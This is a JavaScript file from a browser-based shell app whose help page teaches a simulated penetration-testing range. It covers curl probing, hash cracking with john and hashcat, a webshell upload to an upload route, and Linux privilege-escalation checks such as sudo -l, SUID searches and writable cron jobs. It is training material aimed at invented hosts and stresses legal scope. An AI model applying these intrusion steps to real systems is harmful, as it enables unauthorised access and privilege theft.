          ['-h (nikto)', 'The host to check.', 'Nikto needs one; without it, it prints its usage.']
        ])),

      sec('Talking HTTP to the target', 'curl and wget: methods, headers, cookies, bodies',
        p('<code>curl</code> is how a request becomes an observation: the status line, the headers and the body are all evidence. The range answers only for its own host; anything else fails as out of scope. A session the app hands back is a claim about who the next request is — test what that session may actually read.') +
        cmdTable([
          ['curl <url>', 'Sends one GET and prints the status line, headers and body.', 'The basic observation: what the app answers, and with which headers.'],
          ['curl -I <url>  ·  --head', 'Headers only, no body.', 'Read status and headers quickly without a wall of HTML.'],
          ['curl -X <method> <url>', 'Sends the method you name: GET, POST, PUT, DELETE.', 'Some routes behave differently per method, and that difference is a finding.'],
          ['curl -d "a=1&b=2" <url>  ·  --data  ·  --data-raw', 'Sends a form body, which makes the request a POST.', 'Talk to a login or a search the way its own form does.'],
          ['curl -b "name=value" <url>  ·  --cookie', 'Sends a cookie with the request.', 'Carry a session the app gave you and see what that session may read.'],
          ['curl -H "Header: value" <url>', 'Sends one extra header, including Cookie or Authorization.', 'Test what the app trusts: a token, a role, a proxy header.'],
          ['curl -o <file> <url>', 'Writes the body to a file in this shell and prints the transfer summary.', 'Keep evidence, then inspect or unpack it.'],
          ['curl -s <url>  ·  --silent', 'Hides the progress meter and prints the body.', 'Useful when piping into grep or jq.'],
          ['curl -F <field> <url>', 'Not supported here: this server has no multipart parser, so nothing is sent.', 'Read the tool’s own message for the upload form this target really takes.'],
          ['wget <url>', 'Downloads the page to a file, with a realistic transfer transcript.', 'Same idea as curl -o, with wget’s output.'],
          ['wget -O - <url>', 'Writes to standard output instead of a file.', 'Read a page without creating a file.']
        ])),

      sec('Files the target hands you', 'downloads, archives, strings and inspection',
        p('Evidence is usually a file: an archive, a page, a token. These commands read it without changing the target.') +
        cmdTable([
          ['unzip -l <file>', 'Lists an archive’s entries and sizes without unpacking it.', 'See what is inside before you trust it.'],
          ['unzip -p <file> <entry>', 'Prints one entry to the screen.', 'Read a file out of an archive without scattering files.'],
          ['unzip <file>  ·  unzip -d <dir> <file>', 'Unpacks every entry, optionally into a folder.', 'Compare files, or hand them to other tools.'],
          ['strings <file>', 'Prints the printable runs inside any file.', 'Secrets survive in binaries and archives; this is the quickest look.'],
          ['base64 -d <data>', 'Decodes base64 back to its bytes.', 'Tokens and blobs are often only encoded, not encrypted.'],
          ['xxd <file>', 'Shows bytes and their text side by side.', 'Spot a format, an encoding or a hidden string.'],
          ['jq <filter> <file>', 'Reads JSON and prints the part you ask for.', 'Turn an API answer into the field that matters.'],
          ['… | grep  ·  head  ·  tail  ·  cut  ·  sort  ·  uniq  ·  wc', 'Filters whatever the command on the left printed.', 'The range really pipes: these read the previous output, not a file with that name.']
        ])),

      sec('Tokens and hashes', 'what a hash and a JWT can and cannot tell you',
        p('A hash is not a password and a token is not encryption. Both are claims: one about what a value was, the other about who a request says it is.') +
        cmdTable([
          ['john <hash>', 'Tries the range’s wordlist against a hash found on this target.', 'Shows why a fast unsalted hash of a weak password is not protection.'],
          ['hashcat -m 0 <hash>', 'The same idea with hashcat’s output; -m 0 means raw MD5.', 'Recognising the mode is part of the skill.'],
          ['jwt <token>', 'Decodes a JWT’s header and payload without verifying it.', 'Reading a token is not forging one: the signature is checked with a server-side key.'],
          ['base64 -d <data>', 'Decodes an encoded blob.', 'Most “encrypted-looking” values are only encoded.']
        ]) +
        p('A value proves something only inside the system that made it: the same hash or token copied somewhere else proves nothing.')),

      sec('A foothold: from a request to a shell', 'uploads, the webshell and what changes',
        p('A foothold is a small amount of code running where the target runs it. The range models the common shape: an upload route that names the file in the request itself, then the server executing what it stored.') +
        ul([
          '<b>Find the upload route first.</b> A directory scan or a page form shows which route accepts a file; do not invent a route that was never offered.',
          '<b>Match the extension to the stack you fingerprinted.</b> The server executes only what its own configuration treats as code.',
          '<b>Upload, then request the uploaded file.</b> A successful upload is not a shell until the server runs it and returns its output.',
          '<b><code>shell</code> opens the session</b> the uploaded file gives you. <code>exit</code> and <code>logout</code> drop back to the web range.',
          '<b>Why it matters:</b> an upload directory that executes files is remote code execution by design. The report’s fix is to store uploads outside the document root and serve them as data.'
        ]) +
        p('The shape this range models is <code>curl -X POST "http://&lt;host&gt;/upload?file=shell.php"</code>, then a request for the file you stored, then <code>shell</code>. The names and content for this particular target are what <code>hint</code> prints; what transfers is recognising an upload route that executes what it stores.')),

      sec('On the box: the shell’s commands', 'id, files, processes and privilege',
        p('Once <code>shell</code> is open, the prompt belongs to the invented Linux host. Everything below acts on that fake box only.') +
        cmdTable([
          ['id  ·  whoami  ·  groups', 'The account and groups the session is running as.', 'Privilege starts here: who you are decides what you may read.'],
          ['hostname  ·  uname -a', 'The machine’s name and kernel string.', 'Version and context, the same way banners work on the web side.'],
          ['pwd  ·  cd <dir>  ·  ls -la [path]', 'Where you are and what is there, including hidden files and permissions.', 'Configuration, keys and backups hide in dotfiles.'],
          ['cat <file>  ·  head  ·  tail', 'Reads a file, or the start or end of it.', 'The quickest way to read configuration and shell history.'],
          ['grep <pattern> <file>', 'Prints only the lines that match.', 'Find a secret or a setting without reading everything.'],
          ['find / -perm -4000 2>/dev/null', 'Lists SUID programs: files that run with their owner’s rights.', 'A classic escalation path. Read the owner before assuming anything.'],
          ['ps  ·  ss', 'Processes and listening sockets on the box.', 'What is running, as whom, and what it listens on.'],
          ['env  ·  cat /etc/passwd', 'Environment variables and local accounts.', 'Configuration leaks, and accounts with real shells.'],
          ['crontab -l', 'Scheduled jobs for this account; system schedules live under /etc.', 'A root job running a file you can write is a path to root.'],
          ['sudo -l', 'What this account may run as another user, and whether a password is needed.', 'The single most useful line of evidence on a box.'],
          ['sudo <command>', 'Runs one permitted command as root.', 'Only what sudo -l allows — and the permitted tool decides the rest.'],
          ['su  ·  su <user>', 'Switches user with a password.', 'Often fails without a credential from elsewhere.'],
          ['echo … > <file>', 'Writes a line to a file you can write.', 'Planted input for a writable job or script.'],
          ['exit  ·  logout', 'Leaves the shell and returns to the web range.', 'Do not lose the session by accident.'],
          ['… | grep  ·  … | head', 'Filters the output of the command on its left, inside the shell too.', 'The same pipe rule as at the web prompt.']
        ])),

      sec('Privilege escalation is reading, not guessing', 'five families of misconfiguration',
        p('Escalation is not a magic string: it is matching what the box lets you do to what runs with more rights than you have. The evidence comes from ordinary commands.') +
        ul([
          '<b>Group membership.</b> Some groups are root by design — a container runtime, an admin group, a log reader. Check <code>id</code> before anything else.',
          '<b>Delegated commands.</b> <code>sudo -l</code> lists what you may run as another user, especially with <code>NOPASSWD</code>. A whole interpreter or package tool is effectively a shell as that user.',
          '<b>Scheduled jobs.</b> A job that runs as root and reads a file or script your account can write is a path, not a lottery.',
          '<b>SUID programs.</b> <code>find / -perm -4000</code> shows what runs with its owner’s rights; read what each program actually does with its arguments.',
          '<b>Keys and history.</b> A readable private key, or a password left in a history file, is a credential — check who it belongs to and what it opens.'
        ]) +
        p('For each one ask: who runs this, with whose rights, and can my account change what it runs or reads? A path that needs a command you cannot run is not a path. The exact line for this floor is what <code>hint</code> eventually gives; work out the category first.') +
        p('The range rotates one of these five paths on every floor, so the list is a map of what to check — not which one this box is:') +
        table(['Path', 'What the box shows', 'What proves it'], [
          ['<code>sudo python3</code>', 'A permitted interpreter or package tool in <code>sudo -l</code>.', 'The tool that runs a shell, and <code>id</code> after it.'],
          ['<code>suid-find</code>', 'A program with the SUID bit owned by root.', 'What that program does with its arguments, proven by <code>id</code>.'],
          ['<code>writable-cron</code>', 'A root job reading a script or file your account can change.', 'The schedule line, the file mode, and the run that proves it.'],
          ['<code>docker-group</code>', 'Membership of a group whose runtime is root by design.', 'The group in <code>id</code>, and the container that proves it.'],
          ['<code>maint-ssh-key</code>', 'A maintenance key left readable on the box.', 'Which account the key belongs to, and the session it opens.']
        ]) +
        p('Never run an exploit you do not understand. Here the target is invented, which is exactly why it is safe to slow down and read.')),

      sec('Objectives, evidence and the report', 'status, hint, loot, notes, report',
        p('The engagement is finished by evidence, not by a feeling. Each objective ticks only when the target has really reached that state, and each one leaves something you can quote.') +
        cmdTable([
          ['status  ·  objectives', 'The floor’s objectives with ticks, plus the campaign depth.', 'The definition of done, at a glance.'],
          ['hint', 'One concrete next command for the first open objective.', 'Unstick without reading the whole guide.'],
          ['loot', 'Secrets and files this floor has yielded.', 'Evidence you can reuse and report.'],
          ['note <text>', 'Adds a note that survives a target reset.', 'Your own record of what you saw and why it matters.'],
          ['report', 'Each ticked objective as severity, evidence and fix.', 'The report is the deliverable of a real engagement.'],
          ['next', 'Only when everything is ticked: closes this floor and opens the next.', 'Progress with fresh secrets each time.']
        ])),

      sec('Questions people ask here', 'short answers to the usual ones',
        ul([
          '<b>Why did a tool say “out of scope” or “no route to host”?</b> Only the hosts <code>targets</code> lists answer here. Everything else is a real network address this page refuses to touch.',
          '<b>Why did SQL injection fail on this target?</b> Some targets are hardened on purpose: the login uses parameters, and the way in is a leaked configuration file the scan points at. A tool saying “not injectable” is a finding, not a bug.',
          '<b>Why can’t I reach the internet?</b> The range has no sockets. Lookups, downloads and scans are answered inside the page from invented data.',
          '<b>Does any of this touch my PC or my files?</b> The target changes nothing on your computer. Files a tool downloads are written into this shell’s own tree; the app’s files are not the target.',
          '<b>Where are the flags?</b> The range’s own flag sits on the target’s staff material and pays the Cyber Desktop practice bank. This page will not print it.',
          '<b>Why does a command I know from real Linux print something odd?</b> The box is a simulation: it implements the commands the lesson needs, and an unprogrammed command falls through to this shell’s bash so you are never blocked by “command not found”.',
          '<b>How do I start over?</b> <code>reset-target</code> rebuilds this floor; <code>reset-campaign</code> goes back to floor 1; <code>breach end</code> or <code>exit</code> leaves the range.',
          '<b>Where is the long help I had before?</b> It is this page: typing <code>help</code> in an engagement opens it, and outside one it opens the Help window’s start page. The window still has a page for every bash command and switch, and <code>help &lt;command&gt;</code> goes straight to one of them.'
        ])),

      sec('Scope, law and the habit', 'why the target is invented',
        p('The target is a page you own, and every machine behind it is invented in memory. That is what makes it safe to practise the exact techniques that would be a crime against a system you do not own or have written permission to test.') +
        p('The habit to take away is not the command. It is scope first, evidence before exploitation, the smallest action that proves the point, and a written finding with a fix. On a real engagement, stop at the first real proof and report it instead of going further.') +
        p('The shell’s <code>guide</code> opens with the same rules, then walks one engagement end to end.'))
    ].join('');

    return { title: 'Target help · ' + brand, body };
  }

  function openManual(topic, shellKey) {
    if (!manual) {
      const TP = window.TerminalPlayground;
      if (!TP || !TP.manual || !TP.manual.create) { if (A.toast) A.toast('The help engine is still loading. Try again in a moment.'); return; }
      manual = TP.manual.create(wrap, {
        focusTerminal: () => { if (inp) inp.focus(); },
        useExample: command => { if (inp) { inp.value = command; inp.focus(); } },
        shellChoices: manualChoices,
        allShells: manualAllShells,
        pickShell: (key, topic) => openManual(topic || '', key),
        targetGuide: () => targetGuidePage(),
        targetGuideOff: () => targetHelpOff()
      });
    }
    if (!manual) return;
    /* a target page that is switched off (or an engagement that has ended) opens the help window's start page
       instead of an empty page — the window itself is never withheld */
    const wantTarget = topic === 'target' && targetHelpReady();
    manual.open(manualFor(shellKey || 'moundshell'), 'sandbox', [], topic === 'target' ? '' : (topic || ''), null);
    if (wantTarget && manual.target) manual.target();
  }

  /* A full screen view owns the whole screen. When the window itself is in fullscreen, anything outside that
     element is not drawn at all, so every kind of full screen is left before the shell appears. */
  function leaveFullscreen() {
    try { if (typeof A !== 'undefined' && A.pageFS && A.pageFS.on && A.pageFS.on()) A.pageFS.set(false); } catch (e) { }
    try { if (typeof A !== 'undefined' && A.termFS && A.termFS.active()) A.termFS.exit(); } catch (e) { }
    try { if (document.fullscreenElement) document.exitFullscreen().catch(() => { }); } catch (e) { }
  }

  function moundshellTabProvider() {
    const sh = roomShellId();
    const isPc = scopeMode === 'pc';
    const extraCmds = moundshellCommands().filter(command => isPc || !command.pcOnly);
    const mcodeCmds = ['/chat', '/code', '/swarm', '/model', '/tool', '/rule', '/autonomy', '/think', '/whip', '/find', '/scan', '/theme', '/color', '/stats', '/new', '/stop', '/submit', '/plan', '/dir', '/reach', '/net', '/help', '/exit'];
    const baseExtra = ['clear', 'cls', 'Clear-Host', 'exit', 'logout', 'langs', 'python3', 'node', 'sqlite3', 'help', 'man', 'shell', 'scope', 'sandbox', 'shop', 'store', 'theme', 'badge'];
    const sbExtra = scopeMode === 'sandbox'
      ? ['open', 'xdg-open', 'start', 'Invoke-Item', 'ii', 'view', 'img', 'display', 'preview', 'exif', 'exiftool', 'unlock', 'decrypt', 'flag', 'flags', 'gallery', 'radar', 'crack', 'masterkey', 'autodecode', 'triage',
        ...(sandboxWorld === 'mystery' ? ['case', 'suspects', 'clues', 'board', 'accuse', 'timeline', 'contradictions'] : [])]
      : [];
    const pcNative = isPc
      ? ['git', 'npm', 'npx', 'node', 'python', 'python3', 'pip', 'docker', 'code', 'curl', 'ssh', 'scp', 'tar', 'zip', 'unzip', 'tree', 'winget', 'choco', 'brew', 'open', 'pbcopy', 'pbpaste', 'mdfind', 'sw_vers', 'sysctl', 'jq', 'rg', 'fd', 'sd', 'free', 'lscpu', 'ip', 'ss', 'dig', 'tools', 'pcdiag', 'interactive']
      : [];
    const commands = () => {
      const set = new Set(baseExtra);
      for (const c of sbExtra) set.add(c);
      for (const c of mcodeCmds) set.add(c);
      for (const c of extraCmds) if (c && c.name) set.add(c.name);
      for (const c of pcNative) set.add(c);
      if (room && room.cmds) for (const k of Object.keys(room.cmds)) set.add(k);
      if (pcSession && pcSession.cmds) for (const k of Object.keys(pcSession.cmds)) set.add(k);
      if (breach) {
        for (const k of ['targets', 'nmap', 'curl', 'gobuster', 'ffuf', 'sqlmap', 'nikto', 'hydra', 'whois', 'dig', 'nslookup', 'status', 'objectives', 'hint', 'loot', 'note', 'report', 'next', 'shell', 'guide', 'reset-target', 'reset-campaign']) set.add(k);
      }
      return Array.from(set);
    };
    const subcommands = (cmd, prior) => {
      if (isPc && cmd === 'pcdiag' && prior.length <= 1) return ['events', 'hash', 'signature', 'copy-preview'];
      if (cmd === 'shell') return availableShells().map(s => s.id);
      if (cmd === 'scope') return ['app', 'sandbox', 'pc'];
      if (cmd === 'sandbox') return ['drama', 'mystery', 'breach', 'scramble', 'seed', 'shop', 'off'];
      if (cmd === 'theme') return ['default', 'amber', 'crimson', 'matrix', 'cyberpunk'];
      if (cmd === 'badge' || cmd === 'handle') return ['default', 'ghost', 'detective', 'shadow', 'viper'];
      if (cmd === 'accuse' && sandboxData && Array.isArray(sandboxData.suspects)) return sandboxData.suspects.map(s => s.last);
      return null;
    };
    const tree = () => {
      if (isPc) return null;
      if (pcSession && pcSession.snapshot) {
        const s = pcSession.snapshot();
        return { tree: s.tree, cwd: s.cwd, home: s.home || [] };
      }
      if (room && room.snapshot) {
        const s = room.snapshot();
        return { tree: s.tree, cwd: s.cwd, home: [] };
      }
      return null;
    };
    const completePaths = isPc ? (async (prefix, opts) => {
      try {
        const r = await fetch('/api/pcshell/complete', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            sessionId: pcSessionId,
            cwd: pcCwd || undefined,
            prefix: prefix || '',
            dirsOnly: !!(opts && opts.dirsOnly),
            shell: shellType
          })
        });
        const d = await r.json().catch(() => null);
        return d && d.ok ? d : null;
      } catch (e) { return null; }
    }) : null;
    const extraWords = () => {
      const words = [];
      if (breach) {
        if (breach.host) words.push(breach.host);
        if (breach.ip) words.push(breach.ip);
        if (Array.isArray(breach.targets)) {
          for (const t of breach.targets) {
            if (typeof t === 'string') words.push(t);
            else if (t) { if (t.host) words.push(t.host); if (t.ip) words.push(t.ip); }
          }
        }
      }
      return words;
    };
    return { shell: sh, commands, extraCommands: extraCmds, subcommands, tree, completePaths, extraWords };
  }

  async function open() {
    if (wrap) { if (minimized) restore(); else inp && inp.focus(); return; }
    try { userColor = localStorage.getItem(COLOR_KEY) || '#7fd1ff'; } catch (e) { userColor = '#7fd1ff'; }
    try {
      const savedSh = localStorage.getItem(SHELL_KEY);
      if (savedSh && typeof savedSh === 'string') shellType = savedSh.toLowerCase();
    } catch (e) { }
    /* leave full screen first, so the shell is always the thing on screen */
    leaveFullscreen();
    const helpDialog = document.querySelector('dialog.tpg-manual[open]');
    if (helpDialog) { try { helpDialog.close(); } catch (e) { } }
    if (!window.TerminalPuzzles || !window.TerminalPuzzles.buildCustomFileRoom) {
      if (typeof A !== 'undefined' && A.toast) A.toast('The terminal engine is still loading. Try again in a moment.', 4000);
      return;
    }
    wrap = document.createElement('div');
    wrap.id = 'aeshellwrap';
    /* above a fullscreen terminal (z-index 9600) and every other overlay, so Ctrl+T always shows the shell. The wrap
       is only the coordinate space for the window: the app behind it stays clickable around the panel. */
    wrap.style.cssText = 'position:fixed;inset:0;z-index:12000;pointer-events:none';
    wrap.innerHTML =
      '<div id="aeshellpanel" aria-label="moundshell">' +
      '<div id="aeshellbar">' +
      '<b class="small" style="' + MONO + '">🐚 moundshell · <span id="aeshellwho">moundshroud@moundshroud</span></b>' +
      '<span id="aeshellbadge" class="aeshell-badge"></span>' +
      '<span style="flex:1"></span>' +
      '<button class="ib aeshell-winbtn" type="button" data-aeshell="min" title="Minimize — Ctrl+T brings the shell straight back" aria-label="Minimize">−</button>' +
      '<button class="ib aeshell-winbtn" type="button" data-aeshell="max" aria-pressed="false" title="Maximize" aria-label="Maximize">□</button>' +
      '<button class="ib aeshell-winbtn" type="button" data-aeshell="close" title="Close the shell (Esc)" aria-label="Close">×</button>' +
      '</div>' +
      '<div class="row aeshell-tools" style="gap:6px;align-items:center;flex-wrap:wrap">' +
      '<select id="aeshelltype" class="ib aeshell-select" aria-label="Shell type" title="Switch between Bash, PowerShell, Command Prompt, Zsh, POSIX sh, WSL, MoundShell (all shells) and other shells on this PC"></select>' +
      '<div class="aeshell-scopes" role="group" aria-label="MoundShell scope mode">' +
      '<button type="button" class="ib aeshell-scope on" id="aeshellscope" aria-pressed="true" title="App only mode — commands only see the Moundshroud app">📦 App only</button>' +
      '<button type="button" class="ib aeshell-scope" id="aeshellscope-sandbox" aria-pressed="false" title="Sandbox mode — expansive Drama PC (24 photos, vaults & flags) + Murder Mystery game; every shell & breach works safely">🏝 Sandbox</button>' +
      '<button type="button" class="ib aeshell-scope" id="aeshellscope-pc" aria-pressed="false" title="Whole PC mode — commands run directly on your computer">🖥 Whole PC</button>' +
      '</div>' +
      '<button type="button" class="ib on" id="aeshellwatch" aria-pressed="true" title="Toggle live app/PC change notices in App only and Whole PC modes">🔔 App changes: ON</button>' +
      '<button type="button" class="ib" id="aeshellinteractive" hidden title="Open a real interactive terminal in the selected Windows shell">Interactive</button>' +
      '<span class="small mute" id="aeshelldesc" style="flex:1;min-width:160px">bash, with this app as the only disk · your repositories live at <b>https://moundhub.com</b> — open the Browser and type that address, or run git here</span>' +
      '<label class="small mute" style="display:inline-flex;align-items:center;gap:3px" title="Colour of your own typing and the prompt in this shell"><input type="color" id="aeshellusercol" aria-label="Colour for your own commands in this shell" style="width:26px;height:22px;padding:0;border:1px solid var(--line);border-radius:5px;background:transparent;cursor:pointer"></label>' +
      '<button class="ib" id="aeshellhelp" title="Open the help window: every command, in the simplest words, with a playground inside it">❓ Help</button>' +
      '<button class="ib" id="aeshellnotes-btn" title="moundshell’s own notepad — separate notes, kept inside the shell (the Notes tab is untouched)">🗒 Notes</button>' +
      '<button class="ib" id="aeshelltargethelp" title="The target of the engagement you are in: every command you can use on it, what each one does there, why you would use it and its switches — no answers printed"' + (breach ? '' : ' hidden style="display:none"') + '>🎯 Target help</button>' +
      '<button class="ib" id="aeshellclear" title="Clear what is on screen only: mcode, an open breach range and everything you were doing stay exactly as they are">Clear</button>' +
      '<button class="ib" id="aeshellrestart" title="Restart moundshell: end this session, reload the app files and start a fresh shell (with the Cyber VM running this signs you in as kali@pentest)">⟲ Restart</button>' +
      '<button class="ib" id="aeshellreset" title="Throw away every change you made in this browser and start from the app\'s files again">Discard my changes</button>' +
      '<button class="ib" id="aeshellreload" title="Reload the app files (your local changes stay)">Reload files</button></div>' +
      '<div class="row aeshell-sandbox-bar" id="aeshellsandboxbar" hidden style="display:none;gap:6px;align-items:center;flex-wrap:wrap">' +
      '<button type="button" class="ib aeshell-sbworld on" data-sbworld="drama" title="Drama PC Sandbox: 100+ juicy files, 24 viewable photos, 8 locked vaults & 44 hidden flags (+1 pt each)">🔥 Drama PC</button>' +
      '<button type="button" class="ib aeshell-sbworld" data-sbworld="mystery" title="Murder Mystery Sandbox: massive forensic homicide investigation with 7 suspects & 20 evidence photos (+5 to +10 bonus pts)">🩸 Murder Mystery</button>' +
      '<button type="button" class="ib aeshell-sbworld" data-sbworld="breach" title="Breaching Sandbox: simulated red-team range for fake websites, Browser libraries, Open Range PCs & OWASP Juice Shop">⚔️ Breaching Sandbox</button>' +
      '<select id="aeshelldiff" class="ib" aria-label="Sandbox difficulty" title="Choose difficulty: Easy, Normal, Hard, Expert, or Random (applies to Drama PC & Murder Mystery)" style="padding:3px 7px;font-size:12px;cursor:pointer">' +
      '<option value="easy">🟢 Easy</option>' +
      '<option value="normal" selected>🟡 Normal</option>' +
      '<option value="hard">🟠 Hard</option>' +
      '<option value="expert">🔴 Expert</option>' +
      '<option value="random">🎲 Random</option>' +
      '</select>' +
      '<span id="aeshelldiffbadge" class="small" hidden style="display:none;font-size:11.5px;opacity:.88;white-space:nowrap" title="Rolled difficulty for Random mode"></span>' +
      '<button type="button" class="aeshell-seed-pill" id="aeshellseed" title="Jump to any seed: click and type or paste a number (or a phrase)">Seed #48219</button>' +
      '<button type="button" class="ib" id="aeshellscramble" title="Scramble & randomize a brand-new seed with all-new characters, scandals/killer, passwords, photos & flags">🎲 Scramble</button>' +
      '<span class="aeshell-seed-entry" style="display:inline-flex;gap:4px;align-items:center">' +
      '<input id="aeshellseedinput" class="aeshell-seed-input" autocomplete="off" autocapitalize="off" spellcheck="false" aria-label="Seed to load in the sandbox" placeholder="type a seed # or phrase" title="Type any seed number (or a phrase) and press Enter to load that exact seed" style="width:168px;background:#020605;border:1px solid #17452c;color:#8ef5bd;border-radius:5px;padding:3px 7px;font-family:inherit;font-size:12px">' +
      '<button type="button" class="ib" id="aeshellseedgo" title="Load the seed typed in the box">⏎ Load seed</button>' +
      '</span>' +
      '<span style="flex:1"></span>' +
      '<span class="aeshell-pts-pill" id="aeshellpts" title="Flag Points earned from Sandbox flags & solved mysteries">🚩 0 pts</span>' +
      '<button type="button" class="ib aeshell-store-btn" id="aeshellstore" title="Open The Hidden Wiki Flag Bazaar on the Fake Dark Web to spend your Flag Points">🏴 Hidden Wiki Store</button>' +
      '</div>' +
      '<pre class="term-fs-out" id="aeshellout" style="margin:0;flex:1;min-height:120px;overflow:auto;padding:8px 12px;border-top:1px solid rgba(255,255,255,.06);' + MONO + ';font-size:12.5px;line-height:1.55;white-space:pre-wrap;word-break:break-word;user-select:text;-webkit-user-select:text;cursor:text"></pre>' +
      '<div class="row term-fs-prompt-row" style="gap:6px;align-items:center;padding:8px 12px 0;border-top:1px solid rgba(255,255,255,.06)">' +
      '<span id="aeshellprompt" style="' + MONO + ';font-size:12.5px;color:#6ee7a0;white-space:nowrap"></span>' +
      '<input id="aeshellcmd" autocomplete="off" autocapitalize="off" spellcheck="false" aria-label="moundshell command" ' +
      'placeholder="bash: ls, cat, grep … · mcode harness: /chat, /code, /swarm, /model, help · ↑ history · / then Enter lists every mcode command · Ctrl+L clears · Ctrl+T opens or hides · Esc closes" style="flex:1;min-width:0"></div>' +
      '<div class="small mute" id="aeshellfoot" style="' + MONO + ';padding:6px 12px 10px">App only mode: mounted on ~/app only. Toggle Whole PC above to control your whole computer.</div>' +
      '<button class="aeshell-resize" id="aeshellresize" type="button" aria-label="Resize the shell window" title="Drag to resize"></button>' +
      '</div>' +
      '<div data-terminal-manual></div>';
    document.body.appendChild(wrap);
    panel = wrap.querySelector('#aeshellpanel');
    out = wrap.querySelector('#aeshellout');
    inp = wrap.querySelector('#aeshellcmd');
    promptEl = wrap.querySelector('#aeshellprompt');
    placeShell();
    bindDrag(wrap.querySelector('#aeshellbar'));
    bindResize(wrap.querySelector('#aeshellresize'));
    panel.querySelector('[data-aeshell="min"]').onclick = minimize;
    panel.querySelector('[data-aeshell="max"]').onclick = toggleMax;
    panel.querySelector('[data-aeshell="close"]').onclick = close;
    wrap.querySelector('#aeshellclear').onclick = resetScreen;
    wrap.querySelector('#aeshellrestart').onclick = restartShell;
    wrap.querySelector('#aeshellreset').onclick = () => { clearOverlay(); overlay = { files: {}, removed: [], written: [], deleted: [] }; close(); open(); };
    wrap.querySelector('#aeshellreload').onclick = () => { close(); open(); };
    wrap.querySelector('#aeshellhelp').onclick = () => openManual('');
    const notesBtn = wrap.querySelector('#aeshellnotes-btn');
    if (notesBtn) notesBtn.onclick = () => { openNotes().catch(e => A.toast('Notes could not open: ' + (e && e.message || e))); };
    wrap.querySelector('#aeshelltargethelp').onclick = () => openManual('target');
    const shellSel = wrap.querySelector('#aeshelltype');
    if (shellSel) shellSel.onchange = () => setShell(shellSel.value);
    const scopeBtn = wrap.querySelector('#aeshellscope');
    if (scopeBtn) scopeBtn.onclick = () => setScope('app');
    const sbScopeBtn = wrap.querySelector('#aeshellscope-sandbox');
    if (sbScopeBtn) sbScopeBtn.onclick = () => setScope('sandbox');
    const pcScopeBtn = wrap.querySelector('#aeshellscope-pc');
    const interactiveBtn = wrap.querySelector('#aeshellinteractive');
    if (interactiveBtn) interactiveBtn.onclick = () => { if (scopeMode === 'pc') exec('interactive'); };
    if (pcScopeBtn) pcScopeBtn.onclick = () => setScope('pc');
    const watchBtn = wrap.querySelector('#aeshellwatch');
    if (watchBtn) watchBtn.onclick = () => {
      if (scopeMode === 'pc') setWatchUpdates('pc', !watchUpdates.pc);
      else if (scopeMode === 'app') setWatchUpdates('app', !watchUpdates.app);
    };
    const sbBar = wrap.querySelector('#aeshellsandboxbar');
    if (sbBar) {
      sbBar.querySelectorAll('[data-sbworld]').forEach(btn => {
        btn.onclick = () => setSandboxWorld(btn.dataset.sbworld);
      });
      const diffSel = sbBar.querySelector('#aeshelldiff');
      if (diffSel) diffSel.onchange = () => setSandboxDifficulty(diffSel.value);
      const scrBtn = sbBar.querySelector('#aeshellscramble');
      if (scrBtn) scrBtn.onclick = () => scrambleSandbox();
      const seedIn = sbBar.querySelector('#aeshellseedinput');
      const loadSeed = () => {
        const v = seedIn ? String(seedIn.value || '').trim() : '';
        if (!v) {
          status('Type a seed number (or a phrase) in the seed box first.');
          paint();
          if (seedIn) seedIn.focus();
          return;
        }
        if (scopeMode !== 'sandbox') setScope('sandbox', { silent: true });
        const data = jumpToSeed(v);
        if (data) {
          status('🎯 Seed #' + data.seed + ' loaded from the seed box — ' + (data.title || 'Sandbox PC'));
          paint();
        }
        if (seedIn) seedIn.value = '';
        if (inp) inp.focus();
      };
      if (seedIn) {
        seedIn.onkeydown = e => {
          e.stopPropagation();
          if (e.key === 'Enter') { e.preventDefault(); loadSeed(); }
          else if (e.key === 'Escape') { e.preventDefault(); seedIn.blur(); if (inp) inp.focus(); }
        };
      }
      const seedGo = sbBar.querySelector('#aeshellseedgo');
      if (seedGo) seedGo.onclick = loadSeed;
      const seedBtn = sbBar.querySelector('#aeshellseed');
      if (seedBtn) seedBtn.onclick = () => { if (seedIn) { seedIn.focus(); seedIn.select(); } };
      const storeBtn = sbBar.querySelector('#aeshellstore');
      if (storeBtn) storeBtn.onclick = () => { openHiddenWikiStore().then(msg => { if (msg) { status(msg); paint(); } }); };
    }
    const stWatch = sandboxStore();
    if (stWatch && stWatch.watch && !stWatch._msBound) {
      stWatch._msBound = true;
      stWatch.watch(() => { syncChrome(); });
    }
    syncTargetHelp();
    const colorInput = wrap.querySelector('#aeshellusercol');
    if (colorInput) {
      colorInput.value = userColor;
      colorInput.oninput = () => {
        userColor = colorInput.value || '#7fd1ff';
        try { localStorage.setItem(COLOR_KEY, userColor); } catch (e) { }
        if (promptEl) promptEl.style.color = userColor;
        paint();
      };
    }
    tabComplete = window.TerminalComplete ? window.TerminalComplete.attach(inp, moundshellTabProvider) : null;
    inp.onkeydown = e => {
      /* while mcode has a list open (/help, /model, /theme, /autonomy, the swarm roles), the arrows and Enter belong
         to that list, not to history or a command */
      if (mcode && mcode.picking && mcode.picking() &&
        (/^Arrow|^Escape$/.test(e.key) || /^(?:Enter|Delete|Backspace)$/.test(e.key) && !inp.value) && mcode.key(e.key)) {
        e.preventDefault();
        return;
      }
      if (tabComplete && tabComplete.handleKey(e)) return;
      if (e.key === 'Enter' && !e.isComposing) { e.preventDefault(); const v = inp.value; inp.value = ''; exec(v); }
      else if (e.key === 'ArrowUp') { e.preventDefault(); history(-1); }
      else if (e.key === 'ArrowDown') { e.preventDefault(); history(1); }
      else if (e.key === 'l' && (e.ctrlKey || e.metaKey)) { e.preventDefault(); resetScreen(); }
      else if (String(e.key).toLowerCase() === 'c' && e.ctrlKey && !e.altKey && !e.metaKey) {
        if (pcBusy && killPcCommand()) { e.preventDefault(); return; }
        if (mcode && mcode.interrupt && mcode.interrupt()) { e.preventDefault(); paint(); if (promptEl) promptEl.textContent = promptText(); }
      }
    };
    /* clicking the output focuses the prompt only when nothing is selected: copying text out of the shell used to
       lose the selection the moment the mouse button came up */
    out.addEventListener('mouseup', () => {
      const sel = window.getSelection ? String(window.getSelection()) : '';
      if (!sel.trim() && inp) inp.focus();
    });
    /* The Pentest user exists only while the Cyber VM runs: if the VM is stopped or the desktop is shut down, the
       prompt follows the VM at once instead of pretending to still be kali@pentest. */
    if (userTimer) clearInterval(userTimer);
    userTimer = setInterval(() => {
      if (!promptEl) return;
      /* the VM went away: the Pentest sign-in goes with it, so starting the VM again cannot bring kali back unasked */
      if (pentestUser && !vmRunning()) pentestUser = false;
      const want = promptText();
